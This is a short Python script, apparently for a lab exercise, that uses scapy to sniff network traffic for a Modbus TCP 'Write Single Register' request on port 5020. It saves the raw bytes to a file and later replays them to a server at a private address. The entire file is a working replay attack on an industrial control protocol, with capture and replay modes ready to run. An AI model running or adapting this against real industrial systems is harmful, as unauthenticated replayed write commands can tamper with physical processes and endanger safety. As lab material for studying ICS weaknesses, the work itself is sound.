#!/usr/bin/env python3

import sys
import socket
import time
from scapy.all import sniff, TCP, Raw

MODBUS_PORT = 5020
SERVER_IP = "192.168.56.101"
CAPTURE_FILE = "captured_write.bin"

WRITE_SINGLE_REGISTER_FUNCTION_CODE = 6


def capture_write_message():
    print(f"Sniffing for Write Single Register message "
          f"( {WRITE_SINGLE_REGISTER_FUNCTION_CODE})...")

    captured = {"done": False}

    def handle_packet(packet):
        if captured["done"]:
            return
        if packet.haslayer(TCP) and packet.haslayer(Raw):
            payload = bytes(packet[Raw].load)
            if len(payload) >= 8 and payload[7] == WRITE_SINGLE_REGISTER_FUNCTION_CODE:
                with open(CAPTURE_FILE, "wb") as f:
                    f.write(payload)
                print(f"Captured a write message! Saved {len(payload)} bytes "
                      f"to {CAPTURE_FILE}")
                print(f"Raw bytes: {payload.hex()}")
                captured["done"] = True

    sniff(
        iface="enp0s3",
        filter=f"tcp port {MODBUS_PORT}",
        prn=handle_packet,
        stop_filter=lambda pkt: captured["done"],
        timeout=60, 
    )

    if not captured["done"]:
        print("Timed out without capturing a write message. ")


def replay_message():
    try:
        with open(CAPTURE_FILE, "rb") as f:
            payload = f.read()
    except FileNotFoundError:
        return

    print(f"Replaying {len(payload)} captured bytes to {SERVER_IP}:{MODBUS_PORT}")
    print(f"Raw bytes being sent: {payload.hex()}\n")

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    sock.connect((SERVER_IP, MODBUS_PORT))
    sock.sendall(payload)

    response = sock.recv(256)
    print(f"Server responded with: {response.hex()}")
    sock.close()
    print("\nReplay complete")



def main():
    if len(sys.argv) != 2 or sys.argv[1] not in ("capture", "replay"):
        print("Usage: python3 b2_replay.py [capture|replay]")
        sys.exit(1)

    if sys.argv[1] == "capture":
        capture_write_message()
    else:
        replay_message()


if __name__ == "__main__":
    main()
